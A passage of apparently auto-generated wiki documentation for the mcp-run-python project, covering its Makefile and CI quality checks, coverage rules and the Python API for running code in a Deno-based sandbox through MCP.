- Zod schema definitions for MCP protocol validation
- Type imports from `@modelcontextprotocol/sdk`
- Cross-module type consistency

Invocation paths:
- [Makefile:49-50](): Direct invocation (depends on `build` target)
- [Makefile:56-57](): Via `make typecheck` (all languages)
- [.pre-commit-config.yaml:33-39](): Pre-commit hook

**Sources:** [Makefile:48-50,56-57](), [.pre-commit-config.yaml:33-39]()

## Tool Invocation Flow

The following diagram shows how developer commands flow through the Makefile to individual tools:

```mermaid
graph TB
    subgraph "High-Level Commands"
        All["make all"]
        Format["make format"]
        Lint["make lint"]
        Typecheck["make typecheck"]
        Test["make test"]
    end
    
    subgraph "Language-Specific Targets"
        FormatTS["make format-ts"]
        FormatPy["make format-py"]
        LintTS["make lint-ts"]
        LintPy["make lint-py"]
        TypecheckTS["make typecheck-ts"]
        TypecheckPy["make typecheck-py"]
    end
    
    subgraph "Tool Invocations"
        DenoFmtCmd["deno task format"]
        RuffFmt["uv run ruff format"]
        RuffFix["uv run ruff check --fix"]
        DenoLintCmd["deno task lint"]
        RuffCheck["uv run ruff check"]
        RuffCheckMode["uv run ruff format --check"]
        DenoTypeCmd["deno task typecheck"]
        BasedpyrightCmd["uv run basedpyright"]
        PytestCmd["uv run coverage run -m pytest"]
        CoverageCmd["uv run coverage report"]
    end
    
    All --> Format
    All --> Typecheck
    All --> Test
    
    Format --> FormatTS
    Format --> FormatPy
    
    Lint --> LintTS
    Lint --> LintPy
    
    Typecheck --> TypecheckTS
    Typecheck --> TypecheckPy
    
    FormatTS --> DenoFmtCmd
    FormatPy --> RuffFmt
    FormatPy --> RuffFix
    
    LintTS --> DenoLintCmd
    LintPy --> RuffCheckMode
    LintPy --> RuffCheck
    
    TypecheckTS --> DenoTypeCmd
    TypecheckPy --> BasedpyrightCmd
    
    Test --> PytestCmd
    Test --> CoverageCmd
```

**Sources:** [Makefile:20-65]()

## Testing and Coverage

### Pytest

Pytest runs the test suite located in `tests/` directory. The test runner is invoked through the `coverage` tool to collect coverage data simultaneously [Makefile:61]().

```bash
# Run tests with coverage collection
uv run coverage run -m pytest -v
```

The `-v` flag enables verbose output, showing individual test names as they execute. Test organization and fixtures are documented in [Testing Strategy](#8.3).

**Sources:** [Makefile:59-62]()

### Coverage Requirements

The project enforces a strict 95% code coverage threshold. Coverage data is collected by pytest and reported after test execution [Makefile:62]().

In CI, coverage data from multiple Python versions (3.10-3.14) is combined and validated:

```bash
# Combine coverage from multiple runs
uvx coverage combine coverage

# Enforce 95% threshold (fails if below)
uvx coverage report --fail-under 95
```

The coverage job in CI aggregates coverage files uploaded by each test matrix job [.github/workflows/ci.yml:68-82]():

1. Test jobs upload coverage files to `coverage/.coverage.py<version>` [.github/workflows/ci.yml:59,61-66]()
2. Coverage job downloads all artifacts with `merge-multiple: true` [.github/workflows/ci.yml:74-77]()
3. Coverage data is combined using `coverage combine` [.github/workflows/ci.yml:81]()
4. Final report enforces the 95% threshold [.github/workflows/ci.yml:82]()

The generated `prepareEnvCode.ts` file is excluded from coverage tracking [.gitignore:16]() since it's a build artifact.

**Sources:** [Makefile:59-62](), [.github/workflows/ci.yml:59,68-82](), [.gitignore:16]()

## CI Integration

GitHub Actions enforces all quality checks in the CI pipeline before allowing code to merge. The workflow is defined in [.github/workflows/ci.yml:1-120]().

### Lint Job

The lint job runs all pre-commit hooks on every file:

```bash
uvx pre-commit run --color=always --all-files --verbose
```

Key configuration:
- Runs on `ubuntu-latest` [.github/workflows/ci.yml:17]()
- Sets up Python 3.13 environment [.github/workflows/ci.yml:12]()
- Caches pre-commit environments [.github/workflows/ci.yml:30-33]()
- Skips `no-commit-to-branch` hook in CI [.github/workflows/ci.yml:36-37]()

**Sources:** [.github/workflows/ci.yml:16-37]()

### Test Job

The test job runs the full test suite across multiple Python versions using a matrix strategy:

```yaml
strategy:
  fail-fast: false
  matrix:
    python-version: ["3.10", "3.11", "3.12", "3.13", "3.14"]
```

Each matrix job:
1. Sets up the specified Python version [.github/workflows/ci.yml:46]()
2. Installs dependencies with `uv sync` [.github/workflows/ci.yml:56]()
3. Runs `make test` [.github/workflows/ci.yml:57]()
4. Tests the CLI with a real example [.github/workflows/ci.yml:60]()
5. Uploads coverage data for later aggregation [.github/workflows/ci.yml:61-66]()

Coverage files are stored with unique names per Python version [.github/workflows/ci.yml:59]() to prevent conflicts during upload.

**Sources:** [.github/workflows/ci.yml:39-66]()

### Coverage Job

The coverage job aggregates and validates coverage across all Python versions:

```bash
# Download all coverage artifacts
# Combine them into a single .coverage file
# Enforce 95% threshold
```

This job:
- Depends on the test job completing [.github/workflows/ci.yml:70]()
- Downloads all coverage artifacts [.github/workflows/ci.yml:73-77]()
- Combines coverage data [.github/workflows/ci.yml:81]()
- Fails the build if coverage is below 95% [.github/workflows/ci.yml:82]()

**Sources:** [.github/workflows/ci.yml:68-82]()

### Check Job

The check job uses `alls-green` action to ensure all previous jobs succeeded [.github/workflows/ci.yml:84-91]():

```yaml
- uses: re-actors/alls-green@release/v1
  with:
    jobs: ${{ toJSON(needs) }}
```

This provides a single status check that branch protection rules can require, rather than requiring each individual matrix job to pass.

**Sources:** [.github/workflows/ci.yml:84-91]()

## Developer Workflow

The typical developer workflow integrates quality tools at multiple points:

```mermaid
sequenceDiagram
    participant Dev as "Developer"
    participant Git as "Git"
    participant PreCommit as "pre-commit"
    participant Make as "Makefile"
    participant CI as "GitHub Actions"
    
    rect rgb(240, 240, 240)
        Note over Dev,Make: Local Development
        Dev->>Make: make format
        Make->>Dev: Code formatted
        
        Dev->>Make: make typecheck
        Make->>Dev: Types validated
        
        Dev->>Make: make test
        Make->>Dev: Tests pass, 95% coverage
    end
    
    rect rgb(240, 240, 240)
        Note over Dev,PreCommit: Commit Stage
        Dev->>Git: git commit
        Git->>PreCommit: Trigger hooks
        PreCommit->>PreCommit: check-yaml, check-toml
        PreCommit->>PreCommit: codespell
        PreCommit->>PreCommit: format-ts, lint-ts, typecheck-ts
        PreCommit->>PreCommit: format-py, lint-py, typecheck-py
        PreCommit-->>Git: All hooks passed
        Git-->>Dev: Commit created
    end
    
    rect rgb(240, 240, 240)
        Note over Dev,CI: CI Pipeline
        Dev->>Git: git push
        Git->>CI: Trigger workflow
        CI->>CI: Lint job (all pre-commit hooks)
        CI->>CI: Test job (Python 3.10-3.14)
        CI->>CI: Coverage job (aggregate, enforce 95%)
        CI->>CI: Check job (alls-green)
        CI-->>Dev: All checks passed ✓
    end
```

**Manual Quality Commands:**

| Command | Purpose | When to Use |
|---------|---------|-------------|
| `make format` | Format all code | Before committing, to auto-fix style |
| `make lint` | Lint all code | To check for issues without fixing |
| `make typecheck` | Type-check all code | After changing type annotations |
| `make test` | Run tests with coverage | After implementing features |
| `make all` | Run format, typecheck, test | Before pushing to verify everything |

**Pre-commit Integration:**

Pre-commit hooks run automatically on `git commit`. To run manually:

```bash
# Run on all files
uvx pre-commit run --all-files

# Run specific hook
uvx pre-commit run ruff --all-files

# Bypass hooks (not recommended)
git commit --no-verify
```

**Sources:** [Makefile:64-65](), [.pre-commit-config.yaml:1-61](), [.github/workflows/ci.yml:1-120]()

## Configuration Files

Quality tool configuration is centralized in project configuration files:

| Tool | Configuration File | Key Settings |
|------|-------------------|--------------|
| Ruff | `pyproject.toml` | Linting rules, formatting options |
| Basedpyright | `pyproject.toml` | Type checking strictness, Python version |
| Codespell | `pyproject.toml` | Ignored words, file patterns |
| Deno formatter | `deno.jsonc` | Formatting style, line width |
| Deno linter | `deno.jsonc` | Enabled/disabled rules |
| Deno type checker | `deno.jsonc` | Compiler options, lib declarations |
| Coverage | `pyproject.toml` | Omit patterns, source paths |
| Pre-commit | `.pre-commit-config.yaml` | Hook versions, language settings |

Configuration for Deno tooling is documented in [Deno Configuration](#10.2). Python configuration is documented in [Python Configuration](#10.1).

**Sources:** [.pre-commit-config.yaml:12](), [Makefile:25,37,49]()

---

# Page: API Reference

# API Reference

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [mcp_run_python/_cli.py](mcp_run_python/_cli.py)
- [mcp_run_python/code_sandbox.py](mcp_run_python/code_sandbox.py)
- [mcp_run_python/main.py](mcp_run_python/main.py)

</details>



This section provides complete reference documentation for all public APIs exposed by `mcp-run-python`. The codebase offers multiple integration layers to accommodate different use cases, from high-level Python context managers to low-level MCP protocol tools. For architectural context on how these APIs fit into the overall system design, see [Architecture](#5).

**Coverage Scope:**
- **Python APIs** ([9.1](#9.1)): Functions and context managers for embedding Python code execution in applications
- **CLI Interface** ([9.2](#9.2)): Command-line arguments and server modes for standalone deployment
- **MCP Protocol** ([9.3](#9.3)): Tool schemas and data formats for MCP client integration

## API Layers and Entry Points

The system exposes three distinct API layers, each serving different integration patterns:

```mermaid
graph TB
    subgraph "High-Level Python API"
        CodeSandboxFn["code_sandbox()<br/>AsyncContextManager"]
        CodeSandboxCls["CodeSandbox<br/>.eval() method"]
        
        CodeSandboxFn -->|yields| CodeSandboxCls
    end
    
    subgraph "Mid-Level Python API"
        RunMcpServer["run_mcp_server()<br/>Blocking function"]
        PrepDeno["prepare_deno_env()<br/>ContextManager"]
        AsyncPrepDeno["async_prepare_deno_env()<br/>AsyncContextManager"]
        DenoEnvCls["DenoEnv<br/>dataclass"]
        
        PrepDeno -->|yields| DenoEnvCls
        AsyncPrepDeno -->|yields| DenoEnvCls
        RunMcpServer -->|uses| PrepDeno
    end
    
    subgraph "Low-Level CLI API"
        CliLogic["cli_logic()<br/>Function"]
        Cli["cli()<br/>Entry point"]
        
        Cli -->|calls| CliLogic
        CliLogic -->|calls| RunMcpServer
    end
    
    subgraph "MCP Protocol Layer"
        RunPythonCodeTool["run_python_code<br/>Tool"]
        InputSchema["Input Schema<br/>python_code, global_variables"]
        OutputSchema["Output Schema<br/>RunSuccess | RunError"]
        
        RunPythonCodeTool -->|validates| InputSchema
        RunPythonCodeTool -->|produces| OutputSchema
    end
    
    CodeSandboxCls -.calls.-> RunPythonCodeTool
    DenoEnvCls -.spawns server with.-> RunPythonCodeTool
```

**Sources:** [mcp_run_python/code_sandbox.py:1-91](), [mcp_run_python/main.py:1-214](), [mcp_run_python/_cli.py:1-73]()

## Type System Overview

The API uses TypedDict structures and type aliases for cross-language data serialization:

```mermaid
graph LR
    subgraph "Python Input Types"
        CodeStr["str<br/>Python code"]
        GlobalsDict["dict[str, Any]<br/>Global variables"]
        DepsList["list[str]<br/>Package names"]
    end
    
    subgraph "Python Output Types"
        RunSuccess["RunSuccess<br/>TypedDict"]
        RunError["RunError<br/>TypedDict"]
        JsonData["JsonData<br/>TypeAlias"]
        
        RunSuccess -->|contains| JsonData
        RunError -->|excludes| JsonData
    end
    
    subgraph "Configuration Types"
        DenoEnv["DenoEnv<br/>dataclass"]
        Mode["Mode<br/>Literal type"]
        LoggingLevel["LoggingLevel<br/>Literal type"]
        LogHandler["LogHandler<br/>Callable type"]
        
        DenoEnv -->|uses| Mode
        LogHandler -->|receives| LoggingLevel
    end
    
    subgraph "Result Fields"
        StatusField["status: Literal"]
        OutputField["output: list[str]"]
        ReturnField["return_value: JsonData"]
        ErrorField["error: str"]
        
        RunSuccess -->|has| StatusField
        RunSuccess -->|has| OutputField
        RunSuccess -->|has| ReturnField
        RunError -->|has| StatusField
        RunError -->|has| OutputField
        RunError -->|has| ErrorField
    end
    
    CodeStr -->|input to| RunSuccess
    CodeStr -->|input to| RunError
    GlobalsDict -->|input to| RunSuccess
    GlobalsDict -->|input to| RunError
```

**Sources:** [mcp_run_python/code_sandbox.py:12-25](), [mcp_run_python/main.py:17-19]()

## Core API Functions

| Function | Module | Return Type | Primary Use Case |
|----------|--------|-------------|------------------|
| `code_sandbox()` | `code_sandbox` | `AsyncIterator[CodeSandbox]` | High-level async context manager for embedded code execution |
| `async_prepare_deno_env()` | `main` | `AsyncIterator[DenoEnv]` | Async environment preparation without running server |
| `prepare_deno_env()` | `main` | `Iterator[DenoEnv]` | Sync environment preparation for subprocess spawning |
| `run_mcp_server()` | `main` | `int` | Blocking server execution with automatic cleanup |
| `cli_logic()` | `_cli` | `int` | Command-line interface implementation |

**Sources:** [mcp_run_python/main.py:14](), [mcp_run_python/code_sandbox.py:53-91](), [mcp_run_python/_cli.py:16-61]()

## Core API Classes

| Class | Module | Type | Key Methods/Attributes |
|-------|--------|------|----------------------|
| `CodeSandbox` | `code_sandbox` | `dataclass` | `.eval(code, globals)` |
| `DenoEnv` | `main` | `dataclass` | `.cwd: Path`, `.args: list[str]` |

**Sources:** [mcp_run_python/code_sandbox.py:27-51](), [mcp_run_python/main.py:70-74]()

## Type Definitions

### Result Types

```python
# Success result from code execution
class RunSuccess(TypedDict):
    status: Literal['success']
    output: list[str]              # Captured stdout/stderr lines
    return_value: JsonData         # Serialized return value
```

```python
# Error result from code execution or installation
class RunError(TypedDict):
    status: Literal['install-error', 'run-error']
    output: list[str]              # Captured stdout/stderr lines
    error: str                     # Error message
```

**Sources:** [mcp_run_python/code_sandbox.py:15-25]()

### Configuration Types

```python
# Literal type for server modes
Mode = Literal['stdio', 'streamable_http', 'streamable_http_stateless', 'example']

# Literal type for log levels
LoggingLevel = Literal['debug', 'info', 'notice', 'warning', 'error', 'critical', 'alert', 'emergency']

# Callback for log handling
LogHandler = Callable[[LoggingLevel, str], None]

# JSON-serializable data type
JsonData: TypeAlias = 'str | bool | int | float | None | list[JsonData] | dict[str, JsonData]'
```

**Sources:** [mcp_run_python/main.py:17-19](), [mcp_run_python/code_sandbox.py:12]()

## Function Call Hierarchy

This diagram shows the typical call flow from user code to the Deno MCP server:

```mermaid
graph TB
    subgraph "User Code Layer"
        UserApp["User Application Code"]
        UserCLI["Command Line Invocation"]
    end
    
    subgraph "Python Public API"
        CodeSandboxFn["code_sandbox()<br/>line 54-90"]
        RunMcpServerFn["run_mcp_server()<br/>line 22-68"]
        CliLogicFn["cli_logic()<br/>line 16-61"]
    end
    
    subgraph "Python Internal API"
        AsyncPrepDenoEnvFn["async_prepare_deno_env()<br/>line 139-163"]
        PrepDenoEnvFn["prepare_deno_env()<br/>line 76-137"]
        DenoInstallArgsFn["_deno_install_args()<br/>line 165-177"]
        DenoRunArgsFn["_deno_run_args()<br/>line 180-205"]
    end
    
    subgraph "Subprocess Execution"
        DenoInstall["deno run ... noop --deps=..."]
        DenoServer["deno run ... {mode}"]
    end
    
    subgraph "MCP Session"
        StdioClient["stdio_client()<br/>MCP SDK"]
        ClientSession["ClientSession<br/>MCP SDK"]
        CallTool["call_tool('run_python_code', args)"]
    end
    
    UserApp -->|calls| CodeSandboxFn
    UserCLI -->|invokes| CliLogicFn
    
    CodeSandboxFn -->|calls| AsyncPrepDenoEnvFn
    CliLogicFn -->|calls| RunMcpServerFn
    RunMcpServerFn -->|calls| PrepDenoEnvFn
    
    AsyncPrepDenoEnvFn -->|wraps| PrepDenoEnvFn
    PrepDenoEnvFn -->|calls| DenoInstallArgsFn
    PrepDenoEnvFn -->|calls| DenoRunArgsFn
    PrepDenoEnvFn -->|spawns| DenoInstall
    PrepDenoEnvFn -->|returns args for| DenoServer
    
    CodeSandboxFn -->|uses| StdioClient
    StdioClient -->|spawns| DenoServer
    StdioClient -->|creates| ClientSession
    ClientSession -->|exposes| CallTool
```

**Sources:** [mcp_run_python/code_sandbox.py:54-90](), [mcp_run_python/main.py:22-214](), [mcp_run_python/_cli.py:16-61]()

## Parameter Reference Matrix

This table shows all parameters accepted by the main API functions:

| Parameter | `code_sandbox` | `async_prepare_deno_env` | `prepare_deno_env` | `run_mcp_server` | Type | Default |
|-----------|---------------|-------------------------|-------------------|-----------------|------|---------|
| `mode` | ❌ | ✅ | ✅ | ✅ | `Mode` | - |
| `dependencies` | ✅ | ✅ | ✅ | ✅ | `list[str] \| None` | `None` |
| `log_handler` | ✅ | ❌ | ❌ | ❌ | `LogHandler \| None` | `None` |
| `deps_log_handler` | ❌ | ✅ | ✅ | ✅ | `LogHandler \| None` | `None` |
| `allow_networking` | ✅ | ✅ | ✅ | ✅ | `bool` | `True` |
| `http_port` | ❌ | ✅ | ✅ | ✅ | `int \| None` | `None` |
| `return_mode` | ❌ | ✅ | ✅ | ✅ | `Literal['json', 'xml']` | `'xml'` |
| `verbose` | ❌ | ❌ | ❌ | ✅ | `bool` | `False` |

**Note:** `code_sandbox` hardcodes `mode='stdio'` and `return_mode='json'` internally.

**Sources:** [mcp_run_python/code_sandbox.py:54-90](), [mcp_run_python/main.py:22-163]()

## Module Exports

Each module explicitly declares its public API via `__all__`:

```python
# mcp_run_python/main.py
__all__ = 'run_mcp_server', 'DenoEnv', 'prepare_deno_env', 'async_prepare_deno_env'
```

The `code_sandbox` module exports all defined symbols by default (no `__all__` declaration). The CLI module (`_cli.py`) is internal and not intended for import (note the underscore prefix).

**Sources:** [mcp_run_python/main.py:14]()

## Return Value Semantics

### `RunSuccess` Structure

When code execution succeeds, the result contains:

```python
{
    "status": "success",
    "output": ["line 1 from print()", "line 2 from stderr"],
    "return_value": <serialized_python_value>
}
```

The `return_value` field contains the result of evaluating the last expression or explicit `return` statement, serialized to JSON-compatible types. Non-serializable objects are converted to string representations.

### `RunError` Structure

When code execution or dependency installation fails:

```python
{
    "status": "install-error" | "run-error",
    "output": ["dependency installation logs" | "execution output"],
    "error": "Traceback or error message"
}
```

**Sources:** [mcp_run_python/code_sandbox.py:15-25]()

## Environment Lifecycle

The following diagram shows how environment preparation and cleanup work:

```mermaid
graph TB
    subgraph "Context Entry"
        CreateTemp["tempfile.mkdtemp()<br/>Create temporary directory"]
        CopyDeno["shutil.copytree(src, cwd)<br/>Copy deno/ to temp dir"]
        InstallDeps["subprocess.Popen(deno run ... noop)<br/>Install dependencies"]
        YieldEnv["yield DenoEnv(cwd, args)"]
        
        CreateTemp --> CopyDeno
        CopyDeno --> InstallDeps
        InstallDeps --> YieldEnv
    end
    
    subgraph "User Code Execution"
        UserCode["User code runs within context"]
        SpawnServer["User spawns server using DenoEnv.args"]
        
        YieldEnv --> UserCode
        UserCode --> SpawnServer
    end
    
    subgraph "Context Exit"
        Cleanup["finally: shutil.rmtree(cwd)<br/>Remove temporary directory"]
        
        SpawnServer --> Cleanup
    end
```

**Sources:** [mcp_run_python/main.py:104-136]()

## Detailed Sub-Pages

For detailed documentation on specific API layers:

- **[Python API](#9.1)**: Complete reference for `code_sandbox`, environment preparation functions, and data classes
- **[CLI Reference](#9.2)**: Command-line arguments, server modes, and usage examples
- **[MCP Tools Reference](#9.3)**: MCP protocol tool schema, input validation, and output formats

---

# Page: Python API

# Python API

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [mcp_run_python/__init__.py](mcp_run_python/__init__.py)
- [mcp_run_python/code_sandbox.py](mcp_run_python/code_sandbox.py)
- [mcp_run_python/main.py](mcp_run_python/main.py)

</details>



This page documents the public Python API provided by the `mcp_run_python` package. It covers the functions, classes, and type definitions that developers use to integrate Python code execution sandboxing into their applications.

For information about using the command-line interface, see [CLI Reference](#9.2). For details on the underlying MCP protocol implementation, see [MCP Protocol Integration](#5.5).

## Overview

The Python API provides three levels of abstraction for interacting with the sandboxed Python execution environment:

| Level | Function/Context Manager | Use Case |
|-------|--------------------------|----------|
| High-level | `code_sandbox()` | Simplified async API with automatic session management |
| Mid-level | `prepare_deno_env()` / `async_prepare_deno_env()` | Manual control over Deno environment and subprocess lifecycle |
| Low-level | `run_mcp_server()` | Direct subprocess execution with blocking semantics |

All exported public APIs are defined in [mcp_run_python/\_\_init\_\_.py:5-9]() and originate from two primary modules: [mcp_run_python/main.py]() for environment preparation and server execution, and [mcp_run_python/code_sandbox.py]() for the high-level sandbox API.

### API Layer Relationships

```mermaid
graph TB
    subgraph "Public API Functions"
        CodeSandbox["code_sandbox()<br/>AsyncIterator[CodeSandbox]"]
        AsyncPrepare["async_prepare_deno_env()<br/>AsyncIterator[DenoEnv]"]
        SyncPrepare["prepare_deno_env()<br/>Iterator[DenoEnv]"]
        RunServer["run_mcp_server()<br/>int"]
    end
    
    subgraph "Core Data Structures"
        DenoEnvClass["DenoEnv<br/>dataclass"]
        CodeSandboxClass["CodeSandbox<br/>dataclass"]
        RunSuccess["RunSuccess<br/>TypedDict"]
        RunError["RunError<br/>TypedDict"]
    end
    
    subgraph "Internal Implementations"
        StdioClient["stdio_client<br/>MCP SDK"]
        ClientSession["ClientSession<br/>MCP SDK"]
        PrepareLogic["Environment Preparation<br/>temp dir, copy files, install deps"]
        SubprocessMgmt["Subprocess Management<br/>deno run commands"]
    end
    
    CodeSandbox -->|"uses"| AsyncPrepare
    CodeSandbox -->|"uses"| StdioClient
    CodeSandbox -->|"yields"| CodeSandboxClass
    
    AsyncPrepare -->|"wraps"| SyncPrepare
    AsyncPrepare -->|"yields"| DenoEnvClass
    SyncPrepare -->|"yields"| DenoEnvClass
    
    RunServer -->|"uses"| SyncPrepare
    RunServer -->|"uses"| SubprocessMgmt
    
    SyncPrepare -->|"executes"| PrepareLogic
    SyncPrepare -->|"executes"| SubprocessMgmt
    
    CodeSandboxClass -->|"eval returns"| RunSuccess
    CodeSandboxClass -->|"eval returns"| RunError
    
    StdioClient -->|"creates"| ClientSession
    CodeSandboxClass -->|"wraps"| ClientSession
```

Sources: [mcp_run_python/code_sandbox.py:1-91](), [mcp_run_python/main.py:1-214]()

## High-Level API: code_sandbox

### code_sandbox Context Manager

The `code_sandbox()` function is the recommended entry point for most Python applications. It provides an async context manager that handles all setup, teardown, and MCP session management automatically.

**Function Signature:**
```python
async def code_sandbox(
    *,
    dependencies: list[str] | None = None,
    log_handler: LogHandler | None = None,
    allow_networking: bool = True,
) -> AsyncIterator['CodeSandbox']
```

**Parameters:**

| Parameter | Type | Default | Description |
|-----------|------|---------|-------------|
| `dependencies` | `list[str] \| None` | `None` | PyPI packages to install via micropip before code execution |
| `log_handler` | `LogHandler \| None` | `None` | Callback function receiving log messages during dependency installation and code execution |
| `allow_networking` | `bool` | `True` | Whether to grant network access to executed Python code |

**Returns:** An async context manager yielding a `CodeSandbox` instance.

**Implementation Location:** [mcp_run_python/code_sandbox.py:53-91]()

### CodeSandbox Class

The `CodeSandbox` class provides a simple interface for executing Python code in the prepared sandbox environment.

**Class Definition:**
```python
@dataclass
class CodeSandbox:
    _session: ClientSession
    
    async def eval(
        self,
        code: str,
        globals: dict[str, Any] | None = None,
    ) -> RunSuccess | RunError
```

**Method: eval()**

Executes Python code asynchronously in the sandbox.

| Parameter | Type | Description |
|-----------|------|-------------|
| `code` | `str` | Python source code to execute |
| `globals` | `dict[str, Any] \| None` | Dictionary of variables to inject into the global namespace |

**Returns:** Either a `RunSuccess` or `RunError` typed dictionary based on execution outcome.

**Implementation:** [mcp_run_python/code_sandbox.py:31-50]()

### Usage Example Flow

```mermaid
sequenceDiagram
    participant App as "Application Code"
    participant CS as "code_sandbox()"
    participant PrepEnv as "async_prepare_deno_env()"
    participant StdioClient as "stdio_client()"
    participant Session as "ClientSession"
    participant CSClass as "CodeSandbox._session"
    
    App->>CS: async with code_sandbox(dependencies=['numpy'])
    CS->>PrepEnv: async_prepare_deno_env('stdio', ...)
    PrepEnv-->>CS: DenoEnv(cwd, args)
    CS->>StdioClient: stdio_client(StdioServerParameters)
    StdioClient-->>CS: (read, write) streams
    CS->>Session: ClientSession(read, write, logging_callback)
    Session-->>CS: session
    CS-->>App: CodeSandbox(session)
    
    App->>CSClass: await sandbox.eval("import numpy; ...")
    CSClass->>Session: call_tool('run_python_code', {...})
    Session-->>CSClass: ToolResult with JSON content
    CSClass-->>App: RunSuccess or RunError
    
    App->>CS: exit context
    CS->>Session: close session
    CS->>StdioClient: close streams
    CS->>PrepEnv: cleanup temp directory
```

Sources: [mcp_run_python/code_sandbox.py:53-91]()

## Mid-Level API: Environment Preparation

### prepare_deno_env Context Manager

A synchronous context manager that prepares the Deno execution environment without starting an MCP session. This provides more control over subprocess lifecycle and is used internally by `run_mcp_server()`.

**Function Signature:**
```python
def prepare_deno_env(
    mode: Mode,
    *,
    http_port: int | None = None,
    dependencies: list[str] | None = None,
    return_mode: Literal['json', 'xml'] = 'xml',
    deps_log_handler: LogHandler | None = None,
    allow_networking: bool = True,
) -> Iterator[DenoEnv]
```

**Parameters:**

| Parameter | Type | Default | Description |
|-----------|------|---------|-------------|
| `mode` | `Mode` | Required | Server mode: `'stdio'`, `'streamable_http'`, `'streamable_http_stateless'`, or `'example'` |
| `http_port` | `int \| None` | `None` | Port for HTTP modes (required if mode is `streamable_http*`) |
| `dependencies` | `list[str] \| None` | `None` | Python packages to install |
| `return_mode` | `Literal['json', 'xml']` | `'xml'` | Format for tool result serialization |
| `deps_log_handler` | `LogHandler \| None` | `None` | Callback for dependency installation logs |
| `allow_networking` | `bool` | `True` | Whether to grant network access during code execution |

**Returns:** Iterator yielding a `DenoEnv` instance containing the working directory and command-line arguments.

**Behavior:** Creates a temporary directory, copies Deno source files from [mcp_run_python/deno/](), installs dependencies by spawning a subprocess, and yields environment details. On context exit, removes the temporary directory.

**Implementation Location:** [mcp_run_python/main.py:76-137]()

### async_prepare_deno_env Context Manager

An async variant of `prepare_deno_env()` with identical parameters and behavior. It wraps the synchronous version using `asyncio.run_in_executor()` to avoid blocking the event loop during I/O operations.

**Function Signature:**
```python
async def async_prepare_deno_env(
    mode: Mode,
    *,
    http_port: int | None = None,
    dependencies: list[str] | None = None,
    return_mode: Literal['json', 'xml'] = 'xml',
    deps_log_handler: LogHandler | None = None,
    allow_networking: bool = True,
) -> AsyncIterator[DenoEnv]
```

**Implementation:** Uses the `_asyncify()` helper function [mcp_run_python/main.py:212-213]() to execute the synchronous context manager in a thread pool.

**Implementation Location:** [mcp_run_python/main.py:139-163]()

### DenoEnv Data Structure

A simple dataclass representing the prepared Deno environment.

```python
@dataclass
class DenoEnv:
    cwd: Path           # Working directory containing Deno source files
    args: list[str]     # Command-line arguments for 'deno run' command
```

**Fields:**

| Field | Type | Description |
|-------|------|-------------|
| `cwd` | `Path` | Temporary directory path containing copied Deno source files and node_modules |
| `args` | `list[str]` | List of arguments to pass to `deno run` (e.g., `['run', '--allow-net', ...]`) |

**Usage:** Pass these values to subprocess execution or MCP client initialization.

**Definition:** [mcp_run_python/main.py:70-73]()

### Environment Preparation Process

```mermaid
graph TD
    Start["prepare_deno_env() invoked"]
    TempDir["Create temp directory<br/>tempfile.mkdtemp()"]
    CopyFiles["Copy deno/ to temp/<br/>shutil.copytree()"]
    BuildInstallArgs["_deno_install_args()<br/>Build noop command with --deps"]
    SpawnInstall["subprocess.Popen<br/>deno run ... noop --deps=..."]
    StreamLogs["Stream stdout to<br/>deps_log_handler"]
    CheckExit["Check returncode == 0"]
    BuildRunArgs["_deno_run_args()<br/>Build main command"]
    YieldEnv["Yield DenoEnv(cwd, args)"]
    Cleanup["Finally: shutil.rmtree(cwd)"]
    
    Start --> TempDir
    TempDir --> CopyFiles
    CopyFiles --> BuildInstallArgs
    BuildInstallArgs --> SpawnInstall
    SpawnInstall --> StreamLogs
    StreamLogs --> CheckExit
    CheckExit -->|Success| BuildRunArgs
    CheckExit -->|Failure| Raise["Raise RuntimeError"]
    BuildRunArgs --> YieldEnv
    YieldEnv --> UserCode["User code executes"]
    UserCode --> Cleanup
    Raise --> Cleanup
```

Sources: [mcp_run_python/main.py:76-137](), [mcp_run_python/main.py:165-177](), [mcp_run_python/main.py:180-205]()

## Low-Level API: run_mcp_server

### run_mcp_server Function

A blocking function that prepares the environment and runs the MCP server as a subprocess until termination. This is the primary function used by the CLI implementation.

**Function Signature:**
```python
def run_mcp_server(
    mode: Mode,
    *,
    http_port: int | None = None,
    dependencies: list[str] | None = None,
    return_mode: Literal['json', 'xml'] = 'xml',
    deps_log_handler: LogHandler | None = None,
    allow_networking: bool = True,
    verbose: bool = False,
) -> int
```

**Parameters:**

| Parameter | Type | Default | Description |
|-----------|------|---------|-------------|
| `mode` | `Mode` | Required | Server mode to run |
| `http_port` | `int \| None` | `None` | Port for HTTP modes |
| `dependencies` | `list[str] \| None` | `None` | Python packages to install |
| `return_mode` | `Literal['json', 'xml']` | `'xml'` | Tool result format |
| `deps_log_handler` | `LogHandler \| None` | `None` | Callback for dependency logs |
| `allow_networking` | `bool` | `True` | Whether to allow network access |
| `verbose` | `bool` | `False` | If `True`, logs Deno subprocess stdout/stderr to CLI |

**Returns:** Integer exit code from the Deno subprocess (0 for success).

**Behavior:** 
1. Calls `prepare_deno_env()` with provided parameters
2. Spawns a blocking `subprocess.run()` with the prepared `DenoEnv.args` and `DenoEnv.cwd`
3. If `verbose=True`, pipes subprocess output to `sys.stdout` and `sys.stderr`
4. Returns the subprocess exit code

**Implementation Location:** [mcp_run_python/main.py:22-68]()

Sources: [mcp_run_python/main.py:22-68]()

## Type System

### Result Types

The `code_sandbox` API returns strongly-typed results using TypedDict classes to distinguish success from error cases.

#### RunSuccess

Represents successful code execution.

```python
class RunSuccess(TypedDict):
    status: Literal['success']
    output: list[str]           # Lines of stdout/stderr during execution
    return_value: JsonData      # Serialized return value from code
```

**Definition:** [mcp_run_python/code_sandbox.py:15-18]()

#### RunError

Represents failed code execution or dependency installation errors.

```python
class RunError(TypedDict):
    status: Literal['install-error', 'run-error']
    output: list[str]           # Lines of stdout/stderr during execution
    error: str                  # Error message or traceback
```

**Status Values:**
- `'install-error'`: Dependency installation failed
- `'run-error'`: Code execution raised an exception

**Definition:** [mcp_run_python/code_sandbox.py:21-24]()

### Type Aliases

#### JsonData

Recursive type alias representing JSON-serializable Python values.

```python
JsonData: TypeAlias = 'str | bool | int | float | None | list[JsonData] | dict[str, JsonData]'
```

This type is used for:
- The `return_value` field in `RunSuccess`
- The `globals` parameter in `CodeSandbox.eval()`

**Definition:** [mcp_run_python/code_sandbox.py:12]()

#### LogHandler

Type alias for callback functions that receive log messages.

```python
